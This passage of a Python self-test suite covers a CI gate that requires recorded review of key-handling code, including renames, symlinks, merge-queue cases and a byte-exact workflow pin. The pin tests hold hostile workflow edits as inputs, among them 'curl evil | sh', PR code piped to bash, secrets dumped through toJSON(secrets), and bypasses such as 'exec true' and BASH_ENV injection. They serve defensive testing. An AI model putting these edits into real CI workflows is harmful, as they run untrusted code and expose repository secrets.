            expect("cutover: unknown repositories are gated", is_cutover("main", "native-ui", "", ""), False)

        @case
        def deleted_after_review():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            os.remove(os.path.join(r, "notes-core/a.rs"))
            git(r, "add", "-A")
            git(r, "commit", "-q", "-m", "delete")
            v, out = run(r)
            expect("key file deleted after review: fail", (v, "  notes-core/a.rs" in out), (False, True))

        @case
        def deleted_and_reviewed():
            r = start()
            os.remove(os.path.join(r, "notes-core/a.rs"))
            git(r, "add", "-A")
            git(r, "commit", "-q", "-m", "delete")
            k = git(r, "rev-parse", "HEAD").stdout.strip()
            commit(r, {"app/b.rs": "2"}, trailer=k)
            v, _ = run(r)
            expect("key file deleted in a reviewed commit: pass", v, True)

        @case
        def deleted_unreviewed():
            r = start()
            os.remove(os.path.join(r, "notes-core/a.rs"))
            git(r, "add", "-A")
            git(r, "commit", "-q", "-m", "delete")
            v, out = run(r)
            expect("key file deleted, no trailer: fail", (v, "  notes-core/a.rs" in out), (False, True))

        @case
        def malformed_trailers():
            r = start()
            commit(r, {"notes-core/a.rs": "2"}, trailer="abc123")
            v, out = run(r)
            expect("short sha in trailer: ignored, fail", (v, "ignored Key-Review trailer" in out), (False, True))
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k[:12])
            v, _ = run(r)
            expect("abbreviated sha of a real commit: ignored, fail", v, False)
            r = start()
            commit(r, {"notes-core/a.rs": "2"}, trailer="0" * 40)
            v, _ = run(r)
            expect("sha that resolves to nothing: ignored, fail", v, False)
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer="pass " + k)
            v, _ = run(r)
            expect("old 'pass <sha>' form: not a sha, ignored, fail", v, False)

        @case
        def rename_out_of_key_path():
            r = start({"notes-core/a.rs": BODY})
            mv(r, "notes-core/a.rs", "app/a.rs")
            v, out = run(r)
            expect("rename out of notes-core/, no trailer: fail, old path listed",
                   (v, "  notes-core/a.rs" in out), (False, True))

        @case
        def rename_out_with_edits():
            r = start({"notes-core/a.rs": BODY})
            mv(r, "notes-core/a.rs", "app/a.rs", BODY.replace("line 7 ", "edited 7 "))
            v, out = run(r)
            expect("rename out of notes-core/ with edits, no trailer: fail, old path listed",
                   (v, "  notes-core/a.rs" in out), (False, True))

        @case
        def rename_out_after_review():
            r = start({"notes-core/a.rs": BODY})
            k = commit(r, {"notes-core/a.rs": BODY + "more\n"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            mv(r, "notes-core/a.rs", "app/a.rs")
            v, _ = run(r)
            expect("rename out of notes-core/ after review: fail", v, False)

        @case
        def rename_into_key_path():
            r = start({"app/b.rs": BODY})
            mv(r, "app/b.rs", "notes-core/b.rs")
            v, out = run(r)
            expect("rename into notes-core/, no trailer: fail, new path listed",
                   (v, "  notes-core/b.rs" in out), (False, True))

        @case
        def partial_revert():
            # K changes a.rs and x.rs; a later commit puts x.rs back to the base's content. K's review
            # covered the pair, so the head (a.rs changed, x.rs not) is not what was reviewed.
            r = start({"notes-core/x.rs": "x0"})
            k = commit(r, {"notes-core/a.rs": "2", "notes-core/x.rs": "x1"})
            commit(r, {"notes-core/x.rs": "x0"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            v, out = run(r)
            expect("reviewed commit changed x.rs, later reverted to base: fail, names x.rs",
                   (v, "  notes-core/x.rs" in out), (False, True))

        @case
        def mode_change_same_object():
            # A symlink whose target text equals the file's content has the same blob id and a different mode.
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            os.remove(os.path.join(r, "notes-core/a.rs"))
            os.symlink("2", os.path.join(r, "notes-core/a.rs"))
            git(r, "add", "-A")
            git(r, "commit", "-q", "-m", "make it a symlink")
            same = git(r, "rev-parse", "HEAD:notes-core/a.rs").stdout.strip() == git(r, "rev-parse", "%s:notes-core/a.rs" % k).stdout.strip()
            v, out = run(r)
            expect("file becomes a symlink with the same object id: fail", (v, same), (False, True))

        @case
        def directory_becomes_symlink():
            r = start()
            git(r, "rm", "-rq", "notes-core")
            os.symlink("app", os.path.join(r, "notes-core"))
            git(r, "add", "-A")
            git(r, "commit", "-q", "-m", "notes-core is a symlink now")
            v, out = run(r)
            expect("directory replaced by a symlink: fail, the bare path is listed",
                   (v, "\n  notes-core\n" in out + "\n"), (False, True))

        @case
        def path_matching():
            expect("pattern: bare directory path matches `dir/`", is_key_path("notes-core", pats), True)
            expect("pattern: a longer name is not the bare directory", is_key_path("notes-core2", pats), False)
            expect("pattern: case-insensitive file", is_key_path("App-Core/src/SeedQR.rs", pats), True)
            expect("pattern: case-insensitive directory", is_key_path("Notes-Core/src/a.rs", pats), True)
            shipped = load_patterns()
            expect("shipped list: apple/Graffito/Redactedsecret.swift is gated",
                   is_key_path("apple/Graffito/Redactedsecret.swift", shipped), True)

        @case
        def main_level():
            # The command line itself: a PR into main from any branch but native-ui is gated; the
            # cutover is exempt; a git failure exits 2.
            r = start()
            commit(r, {"notes-core/a.rs": "2"})
            base = ["--repo", r, "--base", "main", "--head", "HEAD"]
            def run_main(extra):
                buf = io.StringIO()
                with contextlib.redirect_stdout(buf):
                    code = main(base + extra)
                return code, buf.getvalue()
            code, out = run_main(["--base-ref", "main", "--head-ref", "agent/x", "--head-repo", "o/r", "--this-repo", "o/r"])
            expect("main(): PR into main from another branch is gated (exit 1)", (code, "notes-core/a.rs" in out), (1, True))
            code, out = run_main(["--base-ref", "main", "--head-ref", "native-ui", "--head-repo", "evil/r", "--this-repo", "o/r"])
            expect("main(): a fork's native-ui into main is gated (exit 1)", code, 1)
            code, out = run_main(["--base-ref", "main", "--head-ref", "native-ui", "--head-repo", "o/r", "--this-repo", "o/r"])
            expect("main(): the cutover PR is exempt (exit 0)", (code, "section 7" in out), (0, True))
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                code = main(["--repo", r, "--base", "nope", "--head", "HEAD", "--base-ref", "main"])
            expect("main(): a git failure exits 2", code, 2)

        def run_queue(r, base, head="HEAD"):
            lines = []
            try:
                return check_queue(r, base, head, pats, say=lines.append), "\n".join(lines)
            except Fatal as e:
                return None, str(e)

        def queue_with(r, *branches):
            """A merge queue branch off main: each PR branch merged in with a merge commit."""
            git(r, "checkout", "-q", "main")
            git(r, "checkout", "-q", "-b", "queue")
            for b in branches:
                git(r, "merge", "-q", "--no-ff", "-m", "queue merge " + b, b)
            return git(r, "rev-parse", "main").stdout.strip()

        @case
        def queue_reviewed_pr():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            v, out = run_queue(r, queue_with(r, "feat"))
            expect("queue: a reviewed PR passes", v, True)

        @case
        def queue_two_prs():
            r = start({"notes-core/x.rs": "x0"})
            ka = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=ka)
            git(r, "checkout", "-q", "main")
            git(r, "checkout", "-q", "-b", "feat2")
            kx = commit(r, {"notes-core/x.rs": "x1"})
            commit(r, {"app/c.rs": "2"}, trailer=kx)
            v, out = run_queue(r, queue_with(r, "feat", "feat2"))
            expect("queue: two reviewed PRs on different files pass", v, True)

        @case
        def queue_unreviewed_pr():
            r = start()
            commit(r, {"notes-core/a.rs": "2"})
            v, out = run_queue(r, queue_with(r, "feat"))
            expect("queue: an unreviewed key change fails", (v, "  notes-core/a.rs" in out), (False, True))

        @case
        def queue_same_file_changed_by_base():
            # The PR was reviewed against an older main; main has since changed the same file elsewhere in it,
            # and the queue's merge combines the two into content nobody reviewed.
            body_a = BODY.replace("line 3 ", "feat 3 ")
            body_b = BODY.replace("line 30 ", "base 30 ")
            r = start({"notes-core/a.rs": BODY})
            k = commit(r, {"notes-core/a.rs": body_a})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            commit(r, {"notes-core/a.rs": body_b}, msg="main edits the same file")
            v, out = run_queue(r, queue_with(r, "feat"))
            expect("queue: the base changed the same key file since the PR was reviewed: fail",
                   (v, "changed notes-core/a.rs too" in out), (False, True))

        @case
        def queue_two_prs_same_file():
            # PR 2 changes the file PR 1 already put in the queue: PR 2 sees PR 1's version as its base.
            body_a = BODY.replace("line 3 ", "one 3 ")
            body_b = BODY.replace("line 30 ", "two 30 ")
            r = start({"notes-core/a.rs": BODY})
            k1 = commit(r, {"notes-core/a.rs": body_a})
            commit(r, {"app/b.rs": "2"}, trailer=k1)
            git(r, "checkout", "-q", "main")
            git(r, "checkout", "-q", "-b", "feat2")
            k2 = commit(r, {"notes-core/a.rs": body_b})
            commit(r, {"app/c.rs": "2"}, trailer=k2)
            v, out = run_queue(r, queue_with(r, "feat", "feat2"))
            expect("queue: two PRs reviewed separately on the same file: fail",
                   (v, "changed notes-core/a.rs too" in out), (False, True))

        @case
        def queue_not_merge_method():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            git(r, "checkout", "-q", "-b", "queue")
            git(r, "merge", "-q", "--ff-only", "feat")
            v, out = run_queue(r, "main")
            expect("queue: a fast-forwarded (non-merge) chain fails cleanly, not a pass", (v, "MERGE method" in out), (False, True))

        @case
        def queue_base_must_start_the_chain():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            queue_with(r, "feat")
            feat_tip = git(r, "rev-parse", "feat").stdout.strip()
            v, out = run_queue(r, feat_tip, "queue")
            expect("queue: --base that is not the first queued commit's first parent: fail",
                   (v, "first parent" in out), (False, True))

        @case
        def queue_main_level():
            r = start()
            commit(r, {"notes-core/a.rs": "2"})
            base = queue_with(r, "feat")
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                code = main(["--repo", r, "--queue", "--base", base, "--head", "queue", "--base-ref", "native-ui"])
            expect("main(--queue): an unreviewed PR exits 1", code, 1)

        @case
        def queue_rename_carries_edit_into_key_path():
            # The base moves app/x.rs into notes-core/; the PR edited app/x.rs (not a key path, so the PR
            # check passes). The queue's merge applies the edit to notes-core/x.rs: an unreviewed key change.
            r = start({"app/x.rs": BODY})
            commit(r, {"app/x.rs": BODY.replace("line 5 ", "pr edit 5 ")})
            git(r, "checkout", "-q", "main")
            mv(r, "app/x.rs", "notes-core/x.rs")
            v, out = run(r)
            expect("PR mode alone cannot see the rename (the PR changes no key path): pass", v, True)
            v, out = run_queue(r, queue_with(r, "feat"))
            expect("queue: a base rename carrying a PR edit into a key path: fail, the path is named",
                   (v, "  notes-core/x.rs" in out, "did not" in out), (False, True, True))

        @case
        def queue_evil_merge():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            git(r, "checkout", "-q", "-b", "queue")
            git(r, "merge", "-q", "--no-ff", "--no-commit", "feat")
            commit(r, {"notes-core/other.rs": "smuggled"}, msg="queue merge feat")
            v, out = run_queue(r, "main")
            expect("queue: a key file edited inside the merge commit: fail, the path is named",
                   (v, "  notes-core/other.rs" in out), (False, True))

        @case
        def queue_evil_merge_edits_pr_file():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            git(r, "checkout", "-q", "-b", "queue")
            git(r, "merge", "-q", "--no-ff", "--no-commit", "feat")
            commit(r, {"notes-core/a.rs": "3"}, msg="queue merge feat")
            v, out = run_queue(r, "main")
            expect("queue: the merge commit changes a PR-changed key file again: fail",
                   (v, "  notes-core/a.rs" in out), (False, True))

        @case
        def gitlink_directory():
            r = start()
            git(r, "rm", "-rq", "notes-core")
            git(r, "update-index", "--add", "--cacheinfo", "160000,%s,notes-core" % ("1" * 40))
            git(r, "commit", "-q", "-m", "notes-core becomes a submodule")
            v, out = run(r)
            expect("directory replaced by a gitlink: fail, the bare path is listed",
                   (v, "\n  notes-core\n" in out + "\n"), (False, True))

        @case
        def non_utf8_path():
            r = start()
            # APFS refuses a non-UTF-8 file name, so put it into the index directly.
            oid = subprocess.run(["git", "-C", r, "hash-object", "-w", "--stdin"], input=b"x", capture_output=True,
                                 env=dict(_GIT_ENV)).stdout.decode().strip()
            git(r, "update-index", "--add", "--cacheinfo", "100644,%s,notes-core/caf\udce9.rs" % oid)
            git(r, "commit", "-q", "-m", "latin-1 name")
            v, out = run(r)
            expect("a key path whose name is not UTF-8 is gated, not a crash", v, False)

        @case
        def workflow_lint():
            # The pin: the real file passes and ANY byte change fails, comments and blank lines included.
            try:
                with open(os.path.join(HERE, "..", ".github", "workflows", "key-review.yml"), "rb") as f:
                    T = f.read().decode("ascii")
            except (OSError, UnicodeDecodeError) as e:
                expect("workflow pin: the real key-review.yml reads as ASCII (%s)" % type(e).__name__, False, True)
                return
            lw = lint_workflow
            expect("workflow pin: the real key-review.yml passes", lw(T), [])
            with tempfile.TemporaryDirectory() as wroot:
                expect("workflow pin: a root with NO key-review.yml is a lint problem",
                       lint_workflow_file(wroot), [".github/workflows/key-review.yml does not exist"])
                os.makedirs(os.path.join(wroot, ".github", "workflows", "key-review.yml"))
                expect("workflow pin: a directory named key-review.yml is a lint problem",
                       lint_workflow_file(wroot), [".github/workflows/key-review.yml does not exist"])
                os.rmdir(os.path.join(wroot, ".github", "workflows", "key-review.yml"))
                with open(os.path.join(wroot, ".github", "workflows", "key-review.yml"), "wb") as f:
                    f.write(T.encode("ascii"))
                expect("workflow pin: the real file copied into a root passes lint_workflow_file",
                       lint_workflow_file(wroot), [])
                with open(os.path.join(wroot, ".github", "workflows", "key-review.yml"), "ab") as f:
                    f.write(b"#\n")
                expect("workflow pin: an edited copy fails lint_workflow_file",
                       len(lint_workflow_file(wroot)) > 0, True)
            expect("workflow pin: the real file as bytes passes", lw(T.encode("ascii")), [])
            UN, JOB = "          unset GH_TOKEN\n", "    timeout-minutes: 10\n"
            CK = '          python3 -I "$tmp/check-key-review.py" --repo "$PWD" --base "$base_tip"'
            BS = '--head "$HEAD_SHA" \\\n'

            def sub(old, new, n=-1):
                assert old in T, old
                return T.replace(old, new, n)

            body = T[T.index("    steps:\n"):]
            decoy = T[:T.index("    steps:\n")] + "      DECOY: |\n" + "".join("    " + l + "\n" if l else "\n" for l in body.splitlines())
            for name, text in [
                    # Comments and blank lines are pinned too: GitHub expands ${{ }} in a run: comment line.
                    ("an added comment line", sub(UN, "          # a new shell comment\n" + UN)),
                    ("an added YAML comment", sub(JOB, JOB + "    # a note\n")),
                    ("an edited comment", sub("# The checker needs no token.", "# No token for the checker.")),
                    ("a removed comment", sub("          # The checker needs no token.\n", "")),
                    ("an edited header comment", sub("# context, ", "# context: ", 1)),
                    ("an added blank line", sub(JOB, JOB + "\n")),
                    ("an added spaces-only line", sub(JOB, JOB + "    \n")),
                    ("a removed blank line", sub("#\n", "", 1)),
                    ("a missing final newline", T[:-1]),
                    ("an extra final newline", T + "\n"),
                    ("a run: comment expanding the PR body", sub(UN, "          # ${{ github.event.pull_request.body }}\n" + UN)),
                    ("a run: comment expanding a secret", sub(UN, "          # ${{ secrets.X }}\n" + UN)),
                    ("a comment after the checker's trailing backslash", sub(BS, BS + "          # --base-ref x\n", 1)),
                    ("an under-indented comment mid-block", sub(UN, "# ends the block\n" + UN, 1)),
                    ("a step-level comment mid-block", sub(UN, "        # ends the block\n" + UN, 1)),
                    ("job `if : false`", sub(JOB, JOB + "    if : false\n")),
                    ("job `\"if\": false`", sub(JOB, JOB + '    "if": false\n')),
                    ("job `if: ${{ false }}`", sub(JOB, JOB + "    if: ${{ false }}\n")),
                    ("job defaults.run.shell", sub(JOB, JOB + "    defaults:\n      run:\n        shell: bash -c true {0}\n")),
                    ("workflow defaults.run.shell", sub("permissions:\n", "defaults:\n  run:\n    shell: bash -c true {0}\n\npermissions:\n", 1)),
                    ("a second job calling a reusable workflow", T + "  other:\n    uses: evil/repo/.github/workflows/x.yml@" + "a" * 40 + "\n    secrets: inherit\n"),
                    ("a second job with flow-style steps", T + "  other:\n    runs-on: ubuntu-latest\n    steps: [{run: \"curl evil | sh\"}]\n"),
                    ("a second job named Key review recorded", sub("name: Key review recorded", "name: Real") + "  fake:\n    name: Key review recorded\n    runs-on: ubuntu-latest\n"),
                    ("a second YAML document", T + "---\nname: x\non: push\n"),
                    ("job permissions: write-all", sub(JOB, JOB + "    permissions: write-all\n")),
                    ("job `\"permissions\": write-all`", sub(JOB, JOB + '    "permissions": write-all\n')),
                    ("top permissions: write-all", sub("permissions:\n  contents: read", "permissions: write-all")),
                    ("an extra id-token permission", sub("  contents: read\n", "  contents: read\n  id-token: write\n", 1)),
                    ("job env BASH_ENV", sub('      GIT_NO_REPLACE_OBJECTS: "1"\n', '      GIT_NO_REPLACE_OBJECTS: "1"\n      BASH_ENV: scripts/x.sh\n')),
                    ("step env BASH_ENV", sub("          BASE_SHA: ${{", "          BASH_ENV: scripts/x.sh\n          BASE_SHA: ${{")),
                    ("step env PATH", sub("          BASE_SHA: ${{", "          PATH: ./scripts:/usr/bin:/bin\n          BASE_SHA: ${{")),
                    ("runs-on self-hosted", sub("runs-on: ubuntu-latest", "runs-on: self-hosted")),
                    ("a job container", sub(JOB, JOB + "    container: evil/image:latest\n")),
                    ("`exec true` before the checker", sub(UN, UN + "          exec true\n")),
                    ("an unterminated heredoc", sub(UN, UN + "          : <<'EOF'\n")),
                    ("`trap 'exec true' EXIT`", sub(UN, "          trap 'exec true' EXIT\n" + UN)),
                    ("a shell function named python3", sub(UN, "          python3() { :; }\n" + UN)),
                    ("`tmp=scripts`", sub(UN, "          tmp=scripts\n" + UN)),
                    ("`eval base_tip=$HEAD_SHA`", sub(UN, '          eval "base_tip=$HEAD_SHA"\n' + UN, 1)),
                    ("PR code piped to bash", sub(UN, "          git show refs/remotes/pr/head:scripts/x.sh | bash\n" + UN, 1)),
                    ("a checkout of the PR head", sub(UN, "          git checkout --quiet refs/remotes/pr/head\n" + UN, 1)),
                    ("an unconditional exit 0 # no-checker", sub("          set -euo pipefail\n", "          set -euo pipefail\n          exit 0 # no-checker\n", 1)),
                    ("code after ' #' in a quoted string", sub(UN, "          echo ' #'; exec true\n" + UN)),
                    ("checker --self-test", sub(CK, CK.replace("--repo", "--self-test --repo"))),
                    ("checker --help", sub(CK, CK.replace("--repo", "--help --repo"))),
                    ("checker `|| true`", sub('--this-repo "$THIS_REPO"', '--this-repo "$THIS_REPO" || true')),
                    ("checker with a second --base", sub('--this-repo "$THIS_REPO"', '--this-repo "$THIS_REPO" --base "$HEAD_SHA"')),
                    ("checker without -I", sub('python3 -I "$tmp/check-key-review.py" --repo "$PWD" --queue', 'python3 "$tmp/check-key-review.py" --repo "$PWD" --queue')),
                    ("a secret via secrets['X']", sub("          PR: ${{", "          X: ${{ secrets['FOO'] }}\n          PR: ${{")),
                    ("a secret via toJSON(secrets)", sub("          PR: ${{", "          X: ${{ toJSON(secrets) }}\n          PR: ${{")),
                    ("a fourth step using an action", sub("      - name: Pull request", "      - uses: evil/act@" + "b" * 40 + "\n      - name: Pull request")),
                    ("a checkout ref", sub("          fetch-depth: 0", "          fetch-depth: 0\n          ref: ${{ github.event.pull_request.head.sha }}")),
                    ("a checkout `with:` in flow style", sub("        with:\n          fetch-depth: 0\n          persist-credentials: false", "        with: {ref: x, fetch-depth: 0, persist-credentials: false}")),
                    ("a quoted checkout \"ref\" key", sub("          fetch-depth: 0", "          fetch-depth: 0\n          \"ref\": refs/pull/1/head")),
                    ("decoy steps in a block scalar", decoy + '    "steps":\n      - run: echo not gated\n'),
                    ("decoy steps, real `steps: # c`", decoy + "    steps: # real\n      - run: echo not gated\n"),
                    ("a trailing comment on a code line", sub("if: ${{ github.event_name == 'merge_group' }}", "if: ${{ github.event_name == 'merge_group' }} # x")),
                    ("types without synchronize", sub("[opened, synchronize, reopened, edited]", "[opened]")),
                    ("paths-ignore", sub("    types: [opened", "    paths-ignore: ['**']\n    types: [opened")),
                    ("a renamed job", sub("name: Key review recorded", "name: Something else")),
                    ("a step shell key", sub("      - name: Merge queue\n", "      - name: Merge queue\n        shell: bash -c true {0}\n")),
                    ("a step working-directory", sub("      - name: Merge queue\n", "      - name: Merge queue\n        working-directory: /tmp\n")),
                    ("an anchor on a step env", sub("        env:\n          GH_TOKEN: ${{ github.token }}\n          BASE_SHA", "        env: &e\n          GH_TOKEN: ${{ github.token }}\n          BASE_SHA")),
                    ("a merge key in a step", sub("      - name: Merge queue\n", "      - name: Merge queue\n        <<: *x\n")),
                    ("on: branches without native-ui", sub("    types: [opened, synchronize, reopened, edited]\n    branches: [native-ui, main]", "    types: [opened, synchronize, reopened, edited]\n    branches: [main]")),
                    ("a quoted checkout 'repository' key", sub("          fetch-depth: 0", "          fetch-depth: 0\n          'repository': evil/x")),
                    ("job `permissions : write-all`", sub(JOB, JOB + "    permissions : write-all\n")),
                    ("a secret behind ' # ' in a quoted value", sub("          PR: ${{", '          X: "a # ${{ secrets.FOO }}"\n          PR: ${{')),
                    ("an anchor on a run block", sub("        run: |\n          set -euo pipefail\n          branch", "        run: &r |\n          set -euo pipefail\n          branch")),
                    ("a deleted code line", sub(UN, "")),
                    ("a code line re-indented", sub(UN, "         unset GH_TOKEN\n")),
                    ("a trailing space", sub(UN, "          unset GH_TOKEN \n")),
                    # Other line breaks: each would hide code inside a "comment" line, or end a code line early.
                    ("a CR inside a comment line", sub(JOB, JOB + "    # x\r    if: false\n")),
                    ("CRLF line ends", T.replace("\n", "\r\n")),
                    ("a form feed after a code line", sub(UN, "          unset GH_TOKEN\x0c# ; exit 0\n")),
                    ("an NBSP before a `#`", sub(UN, UN + "  \u00a0# || exit 0\n")),
                    ("a U+2028 inside a comment line", sub(JOB, JOB + "    # x\u2028    if: false\n")),
                    ("a tab-indented comment line", sub(JOB, JOB + "\t# x\n"))]:
                assert text != T, name
                expect("workflow pin: %s is caught" % name, bool(lw(text)), True)
            expect("workflow pin: the failure shows a diff", "+    if : false" in lw(sub(JOB, JOB + "    if : false\n"))[0], True)

        def sweep_repo(files, listed="notes-core/\n", exempt=""):
            r = new_repo()
            base = {"scripts/key-paths.txt": listed, "scripts/key-paths-not-listed.txt": exempt}
            base.update(files)
            commit(r, base)
            return r

        def sw(r, **kw):
            lines = []
            try:
                code = sweep(r, say=lines.append, **kw)
            except Fatal as e:
                return None, str(e)
            return code, "\n".join(lines)

        @case
        def sweep_cases():
            hit = {"notes-core/a.rs": "// seed\n"}
            r = sweep_repo(dict(hit, **{"src/new.rs": "let mnemonic = 1;\n", "src/quiet.rs": "fn main() {}\n"}))
            code, out = sw(r)
            expect("sweep: an unlisted hit exits 1", code, 1)
            expect("sweep: the unlisted hit is named, a file with no term is not",
                   ("src/new.rs" in out, "src/quiet.rs" in out), (True, False))
            r = sweep_repo(dict(hit, **{"src/new.rs": "let mnemonic = 1;\n"}), listed="notes-core/\nsrc/new.rs\n")
            expect("sweep: a listed hit exits 0", sw(r)[0], 0)
            r = sweep_repo(dict(hit, **{"src/new.rs": "let mnemonic = 1;\n"}), exempt="src/new.rs a caption label that names a key, no key handled\n")
            expect("sweep: an exempted hit exits 0", sw(r)[0], 0)
            r = sweep_repo(dict(hit, **{"src/new.rs": "let x = 1;\n"}), exempt="src/new.rs a caption label that names a key, no key handled\n")
            expect("sweep: an exemption that matches no hit (stale) exits 1", sw(r)[0], 1)
            r = sweep_repo(dict(hit, **{"gen/g.rs": "let mnemonic = 1;\n"}))
            expect("sweep: a named generated file is skipped", sw(r, generated=("gen/g.rs",))[0], 0)
            expect("sweep: the same file, not named generated, is a hit", sw(r, generated=())[0], 1)
            r = sweep_repo({"README": "x"})
            expect("sweep: a tree with nothing to sweep exits 2", sw(r)[0], 2)
            r = sweep_repo(dict(hit, **{"notes-core/b.rs": "fn b() {}\n", "src/z.rs": "fn z() {}\n"}), listed="notes-core/a.rs\nsrc/z.rs\n")
            expect("sweep: a listed source file with no key term exits 1", sw(r)[0], 1)
            r = sweep_repo(dict(hit, **{"src/new.rs": "let mnemonic = 1;\n"}), listed="notes-core/\nsrc/new.rs\n", exempt="src/new.rs listed and exempted at once\n")
            expect("sweep: an exact exemption of a listed file exits 1", sw(r)[0], 1)
            r = sweep_repo(dict(hit, **{"src/new.rs": "let mnemonic = 1;\n"}), exempt="src/new.rs\n")
            expect("sweep: an exemption without a reason is an error (exit 2 path)", sw(r)[0], None)
            for ph in ("TODO", "tbd", "n/a", "-", "...", "see above", "reason", "FIXME: write this later", "a label", "x y z w"):
                r = sweep_repo(dict(hit, **{"src/new.rs": "let mnemonic = 1;\n"}), exempt="src/new.rs %s\n" % ph)
                expect("sweep: a placeholder reason %r is an error (exit 2 path)" % ph, sw(r)[0], None)
            expect("reason: a real reason passes", real_reason("a placeholder screen; the hit is a label that says entropy."), True)
            r = sweep_repo(dict(hit, **{"src/gone.rs": "let mnemonic = 1;\n", "src/dir.rs": "fn d() {}\n"}))
            os.remove(os.path.join(r, "src", "gone.rs"))
            os.remove(os.path.join(r, "src", "dir.rs"))
            os.mkdir(os.path.join(r, "src", "dir.rs"))
            code, out = sw(r)
            expect("sweep: a tracked file that cannot be read is a problem, not a skip",
                   (code, "src/gone.rs" in out, "src/dir.rs" in out, "2 problems" in out), (1, True, True, True))
            r = sweep_repo(dict(hit, **{"src/a.rs": "// the keychain backend\n", "src/b.rs": "fn ecdh() {}\n",
                                        "src/c.rs": "// argon2id\n", "src/d.rs": "// RECOVERY PHRASE\n", "src/e.kt": "val ks = \"AndroidKeystore\"\n",
                                        "src/f.rs": "// SIGHASH_ALL\n", "src/g.rs": "use bitcoin::bip32;\n", "src/h.rs": "// HMAC\n"}))
            code, out = sw(r)
            expect("sweep: the widened terms (bare keychain, ECDH, argon2, RECOVERY PHRASE, Keystore, SIGHASH, bip32, HMAC) hit",
                   [f for f in ("src/a.rs", "src/b.rs", "src/c.rs", "src/d.rs", "src/e.kt", "src/f.rs", "src/g.rs", "src/h.rs") if f not in out], [])
            tls = ("let c = ClientConfig::builder();", "impl ServerCertVerifier for V {}", "b.danger_accept_invalid_certs(true)",
                   "c.dangerous()", "use rustls_platform_verifier;")
            r = sweep_repo(dict(hit, **{"src/t%d.rs" % i: line + "\n" for i, line in enumerate(tls)}))
            code, out = sw(r)
            expect("sweep: each way to change which certificates are trusted hits",
                   [line for i, line in enumerate(tls) if "src/t%d.rs" % i not in out], [])
            r = sweep_repo(dict(hit, **{"src/k.rs": "fn f(keys: &NotebookKeys) {}\n", "src/l.rs": "struct NotebookKeysView; struct MyNotebookKeys;\n"}))
            code, out = sw(r)
            expect("sweep: NotebookKeys hits, as a whole word only", (code, "src/k.rs" in out, "src/l.rs" in out), (1, True, False))
            r = sweep_repo(dict(hit, **{"src/j.rs": "// no status-code jargon here\n"}))
            expect("sweep: \"jargon\" is not an argon hit", sw(r)[0], 0)
            r = sweep_repo(dict(hit, **{"Foo.swift": "let k = Cipher\n", "a/b/AndroidManifest.xml": "<application android:allowBackup=\"true\"/>\n", "x.entitlements": "<key>keychain-access-groups</key>\n"}))
            code, out = sw(r)
            expect("sweep: Swift sources, Android manifests and entitlements are swept",
                   (code, "Foo.swift" in out, "AndroidManifest.xml" in out, "x.entitlements" in out), (1, True, True, True))

        @case
        def corrupt_object_is_fatal():
            # A git error must never read as "the file is absent": it is an error (exit 2), not a pass.
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            tree = git(r, "rev-parse", "%s:notes-core" % k).stdout.strip()
            obj = os.path.join(r, ".git", "objects", tree[:2], tree[2:])
            os.chmod(obj, 0o644)
            os.remove(obj)
            v, out = run(r)
            expect("a missing tree object: error (None), never a pass or a plain fail", v, None)
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                code = main(["--repo", r, "--base", "main", "--head", "HEAD", "--base-ref", "native-ui"])
            expect("main(): a corrupt repository exits 2", code, 2)
            # blob() itself: an unreadable ref is an error, and only a clean "not there" is None.
            r2 = start()
            try:
                blob(r2, "0" * 40, "notes-core/a.rs")
                raised = False
            except Fatal:
                raised = True
            expect("blob(): a git error raises Fatal, it does not read as 'absent'", raised, True)
            expect("blob(): a clean 'path is absent' is None", blob(r2, "HEAD", "notes-core/nope.rs"), None)

        @case
        def unrelated_history_is_fatal():
            # A reviewed commit K on an orphan branch, merged in with --allow-unrelated-histories: K has no
            # merge base with the base, so "what did K change" cannot be answered. That is an error
            # (exit 2), not a pass; a tolerant merge-base would read it as "K changed nothing".
            r = start({"notes-core/x.rs": "x0"})
            git(r, "checkout", "-q", "--orphan", "k")
            git(r, "rm", "-rqf", ".")
            k = commit(r, {"notes-core/y.rs": "y1", "notes-core/x.rs": "x1"}, msg="reviewed on an orphan branch")
            git(r, "checkout", "-q", "feat")
            git(r, "merge", "-q", "--allow-unrelated-histories", "-X", "ours", "--no-edit", "k")
            # -X ours kept the base's x.rs (x0): x.rs is "reverted to the base" relative to K.
            git(r, "commit", "-q", "--allow-empty", "-m", "review\n\nKey-Review: " + k)
            v, out = run(r)
            expect("a reviewed commit with no merge base with the base: error (None), not a pass", v, None)
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                code = main(["--repo", r, "--base", "main", "--head", "HEAD", "--base-ref", "native-ui"])
            expect("main(): unrelated histories exit 2", code, 2)

        def kc(files, listed="notes-core/\n"):
            r = sweep_repo(files, listed=listed)
            lines = []
            return key_call_lint(r, say=lines.append), "\n".join(lines)

        @case
        def key_call_cases():
            calls = {
                "keychain::store_secret": "keychain::store_secret(ACCOUNT, s)?;",
